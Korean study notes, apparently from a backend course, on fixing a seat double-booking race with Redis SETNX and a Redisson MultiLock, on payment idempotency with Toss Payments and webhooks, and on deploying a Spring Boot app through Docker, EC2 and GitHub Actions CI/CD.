왜 10명이냐? → DB 커넥션(`Hikari 풀`)의 크기는 기본 10개이기에 동시에 열리는 트랜잭션도 10개로 제한된다. 나머지 22명은 앞선 10개의 트랜잭션이 커밋된 뒤 다시 조회해서 정상 거절(`validateSeatsNotReserved에서 막힘`)된다.

### 원인

좌석이 중복 예매된 이유가 뭘까? → TOCTOU 문제이다.

```bash
             TXA                             TXB
             ───                             ───
(1) validateSeatsNotReserved
   빈 좌석 → 통과
   │
   ├─────────────────────────────▶ (2) validateSeatsNotReserved
   │                                   빈 좌석 → 통과
   │
(3) reserve() → INSERT RESERVED
   │
   ├─────────────────────────────▶ (4) reserve() → INSERT RESERVED
   │                                   │
   COMMIT                              │
   │                                   COMMIT
   ▼                                   ▼
   5행 7번 보유                        5행 7번 보유
```

### 해결

결국, TOCTOU 문제는 검사와 사용을 하나의 원자적 연산으로 해결해야하고 그게 바로 `Redis의 SETNX`이다. (Redis는 싱글 스레드 구조이기 때문에 SETNX가 원자적 연산이다.)

```java
// PayMentService.ready()

// 결제가 끝날 때까지 좌석을 잡아둔다. 실패하면 다른 고객이 결제 중인 좌석이다.
if (!seatHoldRepository.hold(screening.getId(), seatPositions, orderId)) {
    throw new PaymentException(PaymentErrorCode.PAYMENT_SEAT_ALREADY_HELD);
}

// SeatHoldRepository.hold() - Redis 사용

/***
 * 함수 기능: 선택한 좌석을 결제가 끝날 때까지 선점한다.
 * @param screeningId 상영회차 식별자
 * @param seats 선점할 좌석 좌표 목록
 * @param orderId 선점의 주인을 구분하는 주문 번호
 * @return 요청한 좌석을 모두 선점했으면 true, 하나라도 이미 선점되어 있으면 false
 */
public boolean hold(Long screeningId, List<SeatPosition> seats, String orderId) {

    try {
        for (SeatPosition seat : seats) {

            Boolean acquired = redisTemplate.opsForValue()
                    .setIfAbsent(key(screeningId, seat), orderId, HOLD_TTL);

            if (!Boolean.TRUE.equals(acquired)) {
                log.info("[좌석 선점 실패] 이미 선점된 좌석입니다. screeningId={}, seat={}행 {}열",
                        screeningId, seat.seatRow(), seat.seatNumber());
                return false;
            }
        }

        return true;

    } catch (DataAccessException e) {
        log.error("[좌석 선점 중단] Redis 장애로 결제를 진행할 수 없습니다. screeningId={}", screeningId, e);
        throw new PaymentException(PaymentErrorCode.PAYMENT_STORE_UNAVAILABLE);
    }
}`

```

!32개의 동시요청에서 단 1개만 좌석을 예매하게 되었다.

32개의 동시요청에서 단 1개만 좌석을 예매하게 되었다.

### 문제2: 좌석을 하나씩 선점하므로 중간에 실패하면 앞서 잡은 좌석이 5분동안 선점된 상태가 된다.

현재는 `List<SeatPosition> seats`를 순회하면서 각 좌석마다 선점을 하는 구조를 취하고 있다. 그런데 만약, 좌석 3석을 요청하는 경우에 다른 사람이 3석 중 하나를 잡아버린다면?

```java
setIfAbsent(hold:1:5:7, orderId, 5분) -> true
setIfAbsent(hold:1:5:8, orderId, 5분) -> true
setIfAbsent(hold:1:5:9, orderId, 5분) -> false 남이 미리 잡음

-> return false가 되고, 5-7, 5-8은 TTL간 잠금이 되어버린다.
```

그래서 어떻게 해결하나?

→ Redisson의 MultiLock의 개념을 도입한다. 즉, 전 좌석 모두 선점이 가능한 상태인지 확인하고 선점으로 바꿀 때까지 해당 좌석에 대해 락을 걸어버린다.

```java
A: [락] 5-7·5-8·5-9 전부 확인 → 전부 쓰기 → [해제]                                    
B:      └─ 락 대기 ──────────────────────┘ 확인 → 이미 있음 → 아무것도 안 쓰고 실패
```

이로써, `부분 선점 상태`가 만들어지지 않게 된다.

```java
/***
 * 함수 기능: 선택한 좌석을 결제가 끝날 때까지 선점한다.
 * @param screeningId 상영회차 식별자
 * @param seats 선점할 좌석 좌표 목록
 * @param orderId 선점의 주인을 구분하는 주문 번호
 * @return 요청한 좌석을 모두 선점했으면 true, 하나라도 이미 선점되어 있으면 false
 */
public boolean hold(Long screeningId, List<SeatPosition> seats, String orderId) {

    // MultiLock을 통해 각 좌석의 락을 전부 획득하거나, 하나라도 실패하면 이미 잡은 것을 풀고 실패한다.
    RLock multiLock = redissonClient.getMultiLock(seats.stream()
            .map(seat -> redissonClient.getLock(lockKey(screeningId, seat)))
            .toArray(RLock[]::new));

    boolean locked = false;

    try {
        // 1. LCOK_WAIT_SECONDS 동안 기다려도 못 잡으면 false
        locked = multiLock.tryLock(LOCK_WAIT_SECONDS, TimeUnit.SECONDS);

        if (!locked) {
            log.info("[좌석 선점 실패] 다른 요청이 같은 좌석을 처리 중입니다. screeningId={}", screeningId);
            return false;
        }

        List<String> keys = seats.stream()
                .map(seat -> key(screeningId, seat))
                .toList();

        // 2. 모든 선점 키를 조회한다. SETNX
        List<String> holders = redisTemplate.opsForValue().multiGet(keys);

        // 3-1. 하나라도 값이 있으면 이미 선점된 좌석이 있다는 뜻.
        if (holders != null && holders.stream().anyMatch(Objects::nonNull)) {
            log.info("[좌석 선점 실패] 이미 선점된 좌석이 있습니다. screeningId={}", screeningId);
            return false;
        }

        // 3-2. 실제 선점을 진행한다.
        keys.forEach(holdKey -> redisTemplate.opsForValue().set(holdKey, orderId, HOLD_TTL));

        return true;

    } catch (InterruptedException e) {
        Thread.currentThread().interrupt();
        log.error("[좌석 선점 중단] 락 대기 중 인터럽트. screeningId={}", screeningId, e);
        throw new PaymentException(PaymentErrorCode.PAYMENT_STORE_UNAVAILABLE);

    } catch (DataAccessException | RedisException e) {
        log.error("[좌석 선점 중단] Redis 장애로 결제를 진행할 수 없습니다. screeningId={}", screeningId, e);
        throw new PaymentException(PaymentErrorCode.PAYMENT_STORE_UNAVAILABLE);

    } finally { // 4. 락 해제
        if (locked) {
            try {
                multiLock.unlock();
            } catch (RedisException e) {
                log.error("[좌석 락 해제 실패] screeningId={}", screeningId, e);
            }
        }
    }
}
```

1. 락 획득: `multiLock.tryLock()`으로 요청한 모든 좌석의 락을 한 번에 획득한다. 하나라도 못잡으면 `false`를 반환하고 끝낸다.
2. 선점 여부 확인: 락을 쥔 상태에서 `multiGet(keys)`로 선점 키들을 한 번에 조회한다.
3. 분기
    - `holders`에 하나라도 값이 있으면 → 이미 누가 선점했다는 뜻 → 아무것도 쓰지 않고 `false` 반환
    - `holders`가 비어있으면 → `keys.forEach()`로 모든 좌석에 `orderId`를 TTL과 함께 기록하고 `true` 반환
4. 락 해제: `finally`에서 `muliLock.unlock()`을 통해 무조건적으로 모든 좌석의 락 해제.

→ 결국 multiLock을 통해 모든 좌석을 쥔 이후에 선점을 하기 때문에, 중간에 누가 해당 좌석을 선점할 수가 없는 구조이다.

## 멱등성 문제

“결제 승인 요청이 두 번 들어와도 돈은 한 번만 빠지고, 결제 취소 요청이 두 번 들어와도 돈은 한 번만 반환되어야 한다.”

네트워크에서는 `성공했는지 실패했는지 모르는 상태`가 존재한다.

```java
내 서버 - (승인 요청) -> 토스 (승인 완료, 카드에서 돈이 빠져나감)
내 서버 <- (타임아웃, 응답 유실) - 토스
```

내 서버 입장에서는 승인이 됐는지 안 됐는지 알 수 없는 상황이 발생한다. 이때 할 수 있는 선택은 둘 뿐이다.

1. 재시도 안 함: 실제로는 돈이 빠졌는데 예매는 실패 처리 → 고객은 돈만 잃음
2. 재시도 함: 멱등성이 없다면 같은 결제가 두 번 승인 됨 → 고객은 돈을 두 번 냄

멱등성이 보장된다면? → “모르겠으면 그냥 다시 보낸다. 이미 처리됐으면 같은 결과가 돌아올 뿐.”.

### 멱등성으로 해결하는 방법

1. 외부 API 호출: `Idempotency-Key` 헤더

   토스페이먼트는 요청 헤더에 `Idempotency-Key`를 넣으면, API 키, 주소, HTTP 메서드 조합이 같은 요청이 있었는지 확인해 멱등성을 보장한다. 같은 키로 다시 보내면 승인을 다시 하지 않고 처음 결과를 돌려준다.

    ```java
    headers.set("Idempotency-Key", "confirm-" + orderId);
    ```

2. 내 서버 진입점: 상태 기반 멱등

   새로고침으로 결제(`confirm`)요청이 두 번 들어오면, 두 번째 요청은 `Payment`의 상태를 보고 처리한다.

    ```java
    Payment payment = paymentRepository.findByOrderId(orderId);
    
    if (payment.isDone()){
    	return PaymentConfirmResponse.from(payment);
    }
    // payment가 READY 상태일 때만 토스 스인 API 호출
    ```

3. 동시에 들어온 요청

   2번은 요청이 순서대로 올 때만 막힌다. 버튼 연타로 두 요청이 동시에 들어오면 둘 다 `READY`를 보고 통과한다. TOCTOU 문제이다. 그래서 상태 전이 자체를 원자적으로 만든다.

    ```sql
    UPDATE payment
    SET staus = 'IN_PROGRESS'
    WHERE order_id = ?
    AND status = 'READY'
    ```

4. 최우 방어선: DB 유니크 제약

   `order_id`, `payment_key`에 유니크 제약을 걸어 두면, 결제가 두 번 저장되지는 않는다.

5. 웹훅

   이전까지는 내 서버가 토스에 요청했다. (`승인 API, 조회 API`)

   웹훅은 반대로 토스에서 무언가 바뀌었을 때, 토스가 내 서버로 먼저 알려주는 것이다. API 호출과 방향이 반대라 `역방향 API`라고도 불린다.

   토스페이먼츠 개발자센터에 내 서버의 URL(`ex) POST /api/v1/payments/webhook`)을 등록해 두면, 결제 상태가 바뀔 때 다음과 같은 요청이 날아온다.

    ```json
    {
      "eventType": "PAYMENT_STATUS_CHANGED",
      "createdAt": "2026-10-28T20:45:00.000",
      "data": {
        "paymentKey": "B3EvL1cKz9p-kO6XPNpfF",
        "orderId": "CGV-3f9c765d",
        "status": "DONE"
      }
    }
    ```

   HTTP 200을 응답하면 성공으로 보고, 그 외에는 실패로 판단해서 재전송 정책에 따라 몇 차례 다시 보낸다. 응답 기한은 10초이고, 그 안에 200을 안주면 실패로 간주해 일정 기간 뒤 다시 전송한다. 재전송은 간격을 점점 늘려 가며 여러 회차에 걸쳐 이뤄진다.

   그래서 어떻게 웹훅으로 멱등성을 지킬 수 있는데?

   웹훅으로 결제 완료 이벤트가 와도 2번과 같은 원리로, 이미 `DONE`이면 아무것도 안하고 200을 응답함으로써, 멱등성을 지킬 수 있다.


## 외부 API와 통신하는 방법

### RestClient

동기 클라이언트이다. `RestTemplate`의 후속이고, `WebClient`의 Fluent API를 동기 방식으로 가져왔다.

**장점**

- 의존성 추가가 없다.
- 흐름이 코드에 그대로 보인다. 디버거로 한 줄 씩 따라갈 수 있다.

**단점**

- 호출할 API가 늘어나면 보일러플레이트가 쌓인다.
- 재시도는 직접
- 호출 하나당 스레드 하나를 점유한다.

### Feign Client

인터페이스에 애노테이션만 선언하면 구현체를 런타임에 만들어주는 방식.

```java
@FeignClient(name = "toss", url = "${toss.base-url}", configuration = TossFeignConfig.class)
public interface TossClient {

    @PostMapping("/v1/payments/confirm")
    TossConfirmResponse confirm(@RequestBody TossConfirmRequest request);

    @GetMapping("/v1/payments/{paymentKey}")
    TossConfirmResponse get(@PathVariable String paymentKey);
}
```

**장점**

- 호출 코드가 메서드 하나로 끝난다. 동기적, 선언적

**단점**

- 의존성이 추가된다.

**WebClient**

Spring WebFlux의 논블로킹 클라이언트이다. `Mono / Flux`를 반환한다.

```java
return webClient.post()
        .uri("/v1/payments/confirm")
        .bodyValue(request)
        .retrieve()
        .bodyToMono(TossConfirmResponse.class)
        .timeout(Duration.ofSeconds(10))
        .retryWhen(Retry.backoff(2, Duration.ofSeconds(1)));
```

**장점**

- 적은 스레드로 동시 요청을 처리한다. 응답을 기다리는 동안 스레드가 놀지 않는다.
- 여러 API를 병렬 호출할 수 있다.
- 타임아웃, 재시도, 백오프 등 수단들이 내장되어 있다.

**단점**

- 디버깅이 어렵다.
- MVC 환경에서 `.block()`을 붙여 쓰면 이점이 없다.

### 비동기 vs. 동기 어떤걸로?

```java
RestClient: 요청 보냄 -> 스레드 대기 (블로킹) -> 응답 받음 -> 계속
WebClient: 요청 보냄 -> 스레드 반납 -> (다른 일 처리) -> 응답 오면 이어서
```

톰캣 기본 스레드가 200개, API 호출이 3초 걸린다면 → 동시 처리량은 초당 66건이 한계이다. 그 이상 요청이 오면 큐에서 대기하다 타임아웃이 난다. `WebClient`는 3초동안 계속 스레드를 놓아주니, 수십 개 스레드로 수천 건을 처리할 수 있다.

그런데 조건이 붙는다.

`전 구간이 논블로킹이어야 효과가 난다.`

```java
TossConfirmResponse toss = webClient.post()...block(); // 결국 호출하고 또 막힘
paymentRepository.save(payment); // JDBC는 블로킹
```

`JPA`는 블로킹이다. DB 커넥션 풀이 10개라, HTTP 스레드를 아무리 아껴도 `DB에서 병목이 다시 생긴다.` 결국 R2DBC로 전환하지 않는 한 WebClient 도입 이점은 없다.

또한 결제는 `트래픽이 아니라 정확성이 중요한 영역`이고, 각 단계가 앞 단계 결과에 의존하고, 중간에 실패하면 롤백해야하기에, 동기 방식이 맞다.

## 웹훅 사용 이유

다음 상황을 가정해보자.

```java
① 사용자가 결제 완료 → 토스가 success URL로 리다이렉트 → confirm 1차
     reserve() 성공 → 토스 승인 요청
     토스는 승인 처리 ✅  그런데 응답이 타임아웃 (ResourceAccessException)
     → PaymentException(PAYMENT_CONFIRM_FAILED) → 트랜잭션 롤백
     → Payment.status = READY, 예매 없음, 좌석 선점은 TTL까지 잔류

   이 시점: 토스 원장 = 승인됨(돈 빠짐) / 우리 DB = 결제 안 함

② 사용자가 새로고침 → confirm 2차
     findByOrderId → status READY (가드 없음, 그냥 통과)
     reserve() 성공 (1차가 롤백됐으니 좌석 비어 있음)
     토스 승인 요청 → 같은 paymentKey → ALREADY_PROCESSED_PAYMENT (4xx)
     → PAYMENT_CONFIRM_FAILED → 롤백

   결과: 돈은 빠졌고, 예매는 없고, 몇 번 재시
```

위 상황처럼, 결국 2번 동시 요청을 하는데 첫 요청이 성공했는데 토스 측 응답이 서버에 닿지 않으면 나는 결제 실패로 처리한다.

즉, 보낸 요청이 성공했는지 실패했는지 알 수 없다. 그래서 웹훅을 도입한다.

첫 요청이 성공했고, 내 서버에 성공 응답이 오지 않더라도 웹훅으로 요청이 오면 그 결과를 신뢰하여 결제 상태를 바꿔주면 → 내 서버도 해당 좌석이 결제가 되었다고 판단할 수 있다. 이는 결제 취소 때에도 마찬가지이다.

결국 멱등키는 같은 요청이 두 번 들어와도 결제가 두 번 일어나지 않게 보장하는 역할이고 응답을 받지 못한 요청의 결과를 알려주지는 않는다. 그래서 웹훅을 통해 응답의 결과를 알 수 있게끔 해야한다.
</details>

## 5주차 Deploy

<details>
<summary>CI/CD를 통해 배포 자동화하기</summary>
## Deploy 실습

Deploy 실습

### 0. AWS EC2 인스턴스 생성

1. AWS 콘솔에서 EC2 인스턴스를 생성한다.
    - AMI → Ubuntu Server TLS
    - 키 페어 생성 (유형 → ED25519)
    - 키 페어 다운로드 후 권한 변경하기

      SSH가 보안상 `UNPROTECTED PRIVATE KEY FILE`에러를 내며 접속 거부. → 나만 읽을 수 있게 권한 바꾸자.

        ```bash
        icacls "%USERPROFILE%\.ssh\<키 페어 이름>.pem" /inheritance:r
        icacls "%USERPROFILE%\.ssh\<키 페어 이름>.pem" /grant:r"%USERNAME%:R"
        ```

    - 네트워크 설정
    - 보안 그룹 생성
    - 스토리지 구성 (`20 GiB`)
    - 탄력적 IP 할당 및 연결

### **1. 프로젝트 루트에 Dockerfile 생성**

```docker
FROM eclipse-temurin:21-jre-alpine
ENV TZ=Asia/Seoul
RUN apk add --no-cache tzdata
RUN addgroup -S spring && adduser -S spring -G spring
COPY build/libs/*.jar app.jar
USER spring:spring
ENTRYPOINT ["java", "-Duser.timezone=Asia/Seoul", "-Djava.security.egd=file:/dev/./urandom", "-jar", "/app.jar"]
```

**Dockerfile의 역할**

Docker에게 Dockerfile만 던져주면, 알아서 OS를 깔고, Java를 깔고, 파일을 복사하고, 실행 준비까지 해준다.

개발을 하다 보면 로컬에서는 잘 실행되는데, 배포한 EC2 서버에서는 에러가 나는 경우가 있다. (보통 Java 버전이 다르거나 OS 설정이 달라서)

⇒ Dockerfile은 내 코드가 실행되기 위해 필요한 환경(리눅스 OS, Java 21)을 통째로 진공 포장해버린다. 따라서 이 Dockerfile만 있다면, 맥북에서든, 윈도우에서는 100% 똑같이 동작한다.

- **DockerFile 코드 설명**

  > **FROM eclipse-temurin:21-jre-alpine**
  >

  도커 이미지의 뼈대를 가져오는 명령어이다.

    - `eclipse-temurin`: Java 생태계에서 공식적으로 가장 널리 쓰이고 안정적인 OpenJDK 배포판 이름이다.
    - `21-jre`: 가장 핵심적인 부분. 개발할 때는 도구가 다 들어있는 JDK가 필요하지만, 이미 개발된 서버를 단순히 실행만 할 때는 JRE(Java Runtime Environment)만 있으면 된다. JDK 대신 JRE를 사용하면 이미지 용량이 절반 이하로 줄어든다.
    - `alpine`: ‘알파인 리눅스’라는 아주 가벼운 초경량 리눅스 운영체제.

  > **ENV TZ=Asia/Seoul**
  >

  컨테이너 OS 레벨 환경변수. 이 값 하나로 컨테이너 안의 data 명령, 네이티브 라이브러리, 로그 타임 스탬프가 전부 KST가 된다.

  > **RUN addgroup -S spring && adduser -S spring -G spring**
  >
    - `spring`이라는 그룹과 유저를 생성한다.
    - `-S`는 Alpine의 옵션으로 system 계정(로그인 불가, 홈 디렉토리 없음)으로 만든다는 뜻이다.
    - `-G spring`은 이 유저를 spring 그룹에 소속시킨다.

  > **COPY build/libs/*.jar app.jar**
  >

  호스트(현재 GitHub Actions의 실행 환경)에 있는 파일을 도커 컨테이너 안으로 복사하는 명령어이다.

    - `build/libs/*.jar`: 앞선 단계(`./gradlew build`)를 통해 만들어진 Spring Boot의 결과물 (JAR 파일) 경로.
    - `app.jar`: 컨테이너 내부로 복사할 때 파일 이름을 `app.jar`로 변경. 컨테이너의 최상위 경로(`/`)에 위치하게 된다.

  > **USER spring:spring**
  >
    - 이후의 명령과 컨테이너 실행 시점의 프로세스가 root가 아닌 `spring`유저로 동작하도록 전환한다.
    - 따라서 하위 `ENTRYPOINT`의 `java` 프로세스가 비root로 실행된다.

  > **ENTRYPOINT ["java",”-Duser.timezone=Asia/Seoul”,
  "-Djava.security.egd=file:/dev/./urandom", "-jar", "/app.jar"]**
  >

  컨테이너가 켜질 때 가장 먼저, 무조건 실행할 명령어를 지정한다. 이 줄이 없다면 컨테이너는 켜지자마다 바로 종료된다.

    - `"java", "-jar", "/app.jar"`: 터미널에서 `java -jar app.jar`를 입력해서 스프링 부트 서버를 켜는 것과 동일하다.
    - `"-Duser.timezone=Asia/Seoul"`: JVM 레벨에서 기본 타임존을 직접 지정. 가장 우선순위가 높다.
    - `"-Djava.security.egd-file:/dev/./urandom"`: 스프링 부트(내장 톰캣)가 처음 실행될 때, 암호화나 세션 생성에 필요한 난수를 리눅스 운영체제로부터 받아온다.

### 2. Docker Hub Repository 생성

public 레포로 만들 경우 직접 만들지 않아도 된다.

### 3. AWS EC2 인스턴스 생성

Ubuntu user name = `ubuntu`

탄력적 IP 설정 및 연결 → 고정된 IPv4 주소를 설정하게 된다.

보안그룹 설정: 인바운드 규칙 (HTTP, SSH, 8080)

**EC2(Ubuntu)에 Docker 설치**

```bash
# 1. 설치 전 준비 (이전 버전 지우기) - 이전에 깔았던 적이 있다면
sudo apt remove $(dpkg --get-selections docker.io docker-compose docker-compose-v2 docker-doc podman-docker containerd runc | cut -f1)

# 2. Docker 리포지토리 설정
sudo apt update
sudo apt install ca-certificates curl
sudo install -m 0755 -d /etc/apt/keyrings
sudo curl -fsSL https://download.docker.com/linux/ubuntu/gpg -o /etc/apt/keyrings/docker.asc
sudo chmod a+r /etc/apt/keyrings/docker.asc
sudo tee /etc/apt/sources.list.d/docker.sources <<EOF
Types: deb
URIs: https://download.docker.com/linux/ubuntu
Suites: $(. /etc/os-release && echo "${UBUNTU_CODENAME:-$VERSION_CODENAME}")
Components: stable
Architectures: $(dpkg --print-architecture)
Signed-By: /etc/apt/keyrings/docker.asc
EOF

*sudo apt update*

# 3. Docker Engine 및 플러그인 설치
sudo apt install docker-ce docker-ce-cli containerd.io docker-buildx-plugin docker-compose-plugin

# 4. 설치 확인 및 테스트
sudo systemctl status docker
sudo docker run hello-world
```

### 4. GitHub Actions : workflow 연결

**깃허브 리포지토리에 Secret 키 생성 (`변수 총 5개`)**

1. DOCKER_PASSWORD (`도커 허브 계정 비밀번호`)
2. DOCKER_USERNAME (`도커 허브 계정 유저이름`)
3. EC2_HOST (`EC2 DNS 주소`)
4. EC2_KEY (`pem 키`)
5. ENV_VARS(`환경변수 내용을 담은 .env파일`)

**ci.yml**

- PR을 날릴 경우 자동으로 CI 단계가 동작한다.

```yaml
name: CI # master로 머지되기 전에 테스트로 검증하는 워크플로

on:
  pull_request:
    branches: [ "master" ]  # master를 대상으로 하는 PR에서 실행

permissions:
  contents: read # 오직 읽기 권한만 부여

jobs:
  test:
    runs-on: ubuntu-latest

    # @SpringBootTest가 뜨려면 DB와 Redis가 떠 있어야 한다.
    # runner의 localhost로 포트가 열려 application-test.yaml 설정과 그대로 맞는다.
    services:
      mysql:
        image: mysql:8.0  # 잠금/격리 수준 동작이 버전에 따라 달라 로컬과 같은 버전으로 고정
        env:
          MYSQL_ROOT_PASSWORD: root
          MYSQL_DATABASE: cgv_test
        ports:
          - 3306:3306
        # 컨테이너가 떠도 MySQL이 접속을 받기까지는 시간이 걸리므로 준비될 때까지 기다린다
        options: >-
          --health-cmd="mysqladmin ping -h 127.0.0.1 -uroot -proot"
          --health-interval=10s
          --health-timeout=5s
          --health-retries=10

      redis:
        image: redis:7-alpine
        ports:
          - 6379:6379
        options: >-
          --health-cmd="redis-cli ping"
          --health-interval=10s
          --health-timeout=5s
          --health-retries=10

    # .env는 저장소에 없으므로(gitignore) 플레이스홀더를 채울 값을 직접 넣는다.
    # 전부 테스트 전용 더미이며 운영 값과 무관하다.
    env:
      DB_URL: jdbc:mysql://localhost:3306/cgv_test
      DB_USERNAME: root
      DB_PASSWORD: root
      JWT_SECRET: ci-dummy-jwt-secret-key-not-for-production-use
      # 토스가 공식 문서에 공개한 테스트 키
      TOSS_CLIENT_KEY: test_gck_docs_Ovk5rk1EwkEbP0W43n07xlzm
      TOSS_SECRET_KEY: test_gsk_docs_OaPz8L5KdmQXkzRz3y47BMw6

    steps:
		    # PR의 소스 코드를 runner 머신 (여기서는 ubuntu-latest)으로 내려받는다.
      - name: Checkout source code
        uses: actions/checkout@v7
        
				# 프로젝트를 빌드하고 테스트할 수 있도록 JDK 21을 설치한다.
      - name: Set up JDK 21
        uses: actions/setup-java@v6
        with:
          java-version: '21'
          distribution: 'temurin'

				# 실행 환경을 준비하고 의존성 캐시를 설정해 다음 실행부터 빌드를 빠르게 한다.
      - name: Set up Gradle
        uses: gradle/actions/setup-gradle@v6

	      # 유닛 테스트와 통합 테스트를 포함한 전체 테스트를 실행해 PR 코드를 검증한다.
      - name: Run tests
        run: ./gradlew test

				# 테스트가 실패했을 경우 HTML 테스트 리포트를 아티팩트로 올려 7일간 내려받아 볼 수 있게 한다.
      - name: Upload test report
        if: failure()
        uses: actions/upload-artifact@v4
        with:
          name: test-report
          path: build/reports/tests/test
          retention-days: 7
```

- `runs-on`, `services`, `env`는 모두 job 단위 설정으로, steps가 실행되기 위해 준비하는 역할이다.

  `runs-on: ubuntu-latest`: job (`여기서는 test`)을 어떤 머신에서 실행할 지 명시한다. 깃허브가 job마다 새 Ubuntu 가상 머신(runner)을 빌려주고, 모든 step은 해당 머신 위에서 실행된다. job이 끝나면 머신은 폐기되므로 매번 깨끗한 환경에서 시작한다.

  `services`: job이 돌아가는 동안 돌아가는 보조 컨테이너이다. (`여기서는 MySQL, Redis`) steps가 시작되기 전에 먼저 뜨고, `--health-cmd`의 헬스체크가 통과할 때까지 기다린 뒤 첫 step이 실행된다.

  `env`: job 안의 모든 step에서 사용하는 환경 변수이다. 로컬의 `.env` 파일 역할을 대신하는 셈.


**dev-delploy.yml (PR이 통과되고 타깃 브랜치에 push(merge) 되었을 경우 동작한다.)**

```yaml
name: Deploy (dev) # master에 반영된 코드를 EC2에 배포하는 워크플로

# 테스트 검증은 PR 단계의 ci.yaml이 담당하므로 여기서는 빌드와 배포만 한다.
on:
  push:
    branches: [ "master" ]  # 직접 push와 PR 머지 모두 push 이벤트로 실행된다

# 워크 플로에 코드 읽기 권한만 부여 (최소 권한)
permissions:
  contents: read

# 모든 job에서 공유하는 값 (태그에 커밋 SHA를 넣어 배포 버전 추적)
env:
  IMAGE_NAME: ${{ vars.DOCKER_IMAGE_NAME }}
  IMAGE_TAG: dev-${{ github.sha }}

jobs:
  # 1단계: 애플리케이션 빌드 후 Docker 이미지를 Docker Hub에 push
  build-and-push:
    runs-on: ubuntu-latest
    steps:
      # 저장소 코드를 runner로 가져옴
      - name: Checkout source code
        uses: actions/checkout@v7

      # JDK 21 설치
      - name: Set up JDK 21
        uses: actions/setup-java@v6
        with:
          java-version: '21'
          distribution: 'temurin'

      # Gradle 실행 환경 구성 + 의존성 캐싱
      - name: Set up Gradle
        uses: gradle/actions/setup-gradle@v6

      # 실행 가능한 Spring Boot jar 생성
      - name: Build with Gradle
        run: ./gradlew bootJar

      # Secrets에 저장한 계정으로 Docker Hub 로그인
      - name: Login to Docker Hub
        uses: docker/login-action@v4
        with:
          username: ${{ secrets.DOCKER_USERNAME }}
          password: ${{ secrets.DOCKER_PASSWORD }}

      # Dockerfile로 이미지를 만들고 Docker Hub에 업로드
      - name: Build and push image
        run: |
          docker build -t "$IMAGE_NAME:$IMAGE_TAG" .
          docker push "$IMAGE_NAME:$IMAGE_TAG"

  # 2단계: EC2에 접속해 새 이미지로 컨테이너 교체
  deploy:
    needs: build-and-push  # build-and-push가 성공해야 실행
    runs-on: ubuntu-latest
    steps:
    
			# 아래 scp 단계를 위해서 코드를 가져온다.
      - name: Checkout source code
        uses: actions/checkout@v7

      # EC2에 compose 파일 복사
      - name: Copy compose files to EC2
        uses: appleboy/scp-action@v1
        with:
          host: ${{ secrets.EC2_HOST }}
          username: ubuntu
          key: ${{ secrets.EC2_KEY }}
          source: "docker-compose.yml"
          target: "/home/ubuntu/app"

      # EC2에서 애플리케이션 실행
      - name: Deploy to EC2
        uses: appleboy/ssh-action@v1
        env:
          ENV_VARS: ${{ secrets.ENV_VARS }}
        with:
          host: ${{ secrets.EC2_HOST }}
          username: ubuntu
          key: ${{ secrets.EC2_KEY }}
          # 지정한 환경변수를 EC2 쪽 스크립트로 전달
          envs: ENV_VARS,IMAGE_NAME,IMAGE_TAG
          script: |
            
            # 명령이 하나라도 실패하면 즉시 중단
            set -e
            
            # 애플리케이션 배포 디렉토리로 이동
            cd /home/ubuntu/app

            # 애플리케이션 실행에 필요한 환경변수 파일을 생성
            printf '%s\n' "$ENV_VARS" > .env

            # 새 이미지 pull -> 변경된 이미지 실행
            docker compose pull spring-app
            docker compose up -d

            # 사용하지 않는 이전 이미지 정리
            docker image prune -af
```

**참고-** 리눅스 명령어

`cat .env`: .env 파일 내용을 본다.

`ll`: 디렉토리의 내부 파일/디렉토리를 본다.

`sudo docker logs juby`: 내 애플리케이션 로그를 본다.

`sudo docker logs --tail 100 juby`: 컨테이너 로그의 마지막 100줄 확인

**docker.compose.yml**

기존에는 `stop` → `rm` → `rmi` 명령어를 일일이 수행해야 했지만, `docker-compose up -d` 명령어 하나가 기존 컨테이너 중지, 삭제, 새 컨테이너 교체를 알아서 안전하게 처리한다. 추가로 CloudWatch 로그 경로나 리전 설정 등을 바꿀 때 깃허브 액션 스크립트를 수정할 필요 없이, `docker-compose.yml` 파일만 수정하면 된다.

### 5. 실행하기

`http://[IP주소]:[포트번호]` 입력해서 직접 확인.

Nginx 설정 파일을 변경하여 80 요청이 오면 스프링 부트 컨테이너 포트인 8080으로 리버스 프록시 역할을 하게끔 할 수 있다.

**Nginx 설치**

```yaml
# ubuntu 패키지 목록 최신화
sudo apt update

# Nginx 웹 서버 설치
sudo apt install -y nginx

# Nginx 서비스 가동 상태 확인
sudo systemctl status nginx
```

**Nginx 설정 파일**

!80포트로 오는 요청을 8080으로 넘긴다.

80포트로 오는 요청을 8080으로 넘긴다.

**EC2 메모리 보완용 스왑메모리 설정**

```bash
# MySQL CLI 클라이언트 설치
sudo apt install -y mysql-client

# 스왑메모리 설정
sudo fallocate -l 2G /swapfile
sudo chmod 600 /swapfile
sudo mkswap /swapfile
sudo swapon /swapfile
echo '/swapfile none swap sw 0 0' | sudo tee -a /etc/fstab
sudo sysctl -w vm.swappiness=10 
```

### 6. AWS RDS 생성 및 EC2와 연동

1. RDS 콘솔에서 데이터 베이스 생성 (전체 구성)
2. 엔진 옵션 - MySQL
3. 스토리지 자동 조정 비활성화
4. 네트워크 및 연결 설정
    - VPC: `Default VPC`
    - 퍼블릭 엑세스: `아니요`
    - VPC 보안 그룹: 새로 생성
    - 가용 용역: 기본 설정 없음
5. EC2 → RDS 보안 그룹 연동
    - EC2 보안 그룹 ID 복사
    - RDS 보안 그룹 인바운드 규칙 수정
6. **SSH 터널링 사용 (내 로컬에서도 RDS에 접근하기 위해)**

   SSH 터널링이란?

   이미 RDS와 통신할 수 있는 권한을 가진 EC2 서버를 중간 다리(`Bastion Host`)로 삼아 연결하는 방식이다. 현재 내 EC2는 언제든지 RDS에 접속할 수 있다. 따라서 인텔리제이가 EC2에 먼저 SSH(22번 포트)로 접속한 뒤, EC2의 프리패스를 빌려 RDS로 들어가는 원리.

   Step 1. [SSH/SSL] 설정 (다리 놓기)

   !image.png

   !image.png

   Step 2. [General] 설정 (최종 목적지 입력)

   !image.png


!EC2에 Nginx 설치

EC2에 Nginx 설치

!RDS 생성 및 EC2에서 ssh로 접속된 화면

RDS 생성 및 EC2에서 ssh로 접속된 화면

## CI/CD

<aside>
❓

고민해보아요 !!

1. **빌드·테스트·배포 프로세스 단위**를 어떻게 구분할까?

   (ex. Build와 Deploy를 하나의 workflow로 묶을지, 분리할지)

2. 장애가 발생하는 경우 **Roll-back 전략**은 어떻게 설계할까?

   (GitHub Actions에서 이전 이미지로 rollback 트리거를 걸 수 있을까?)

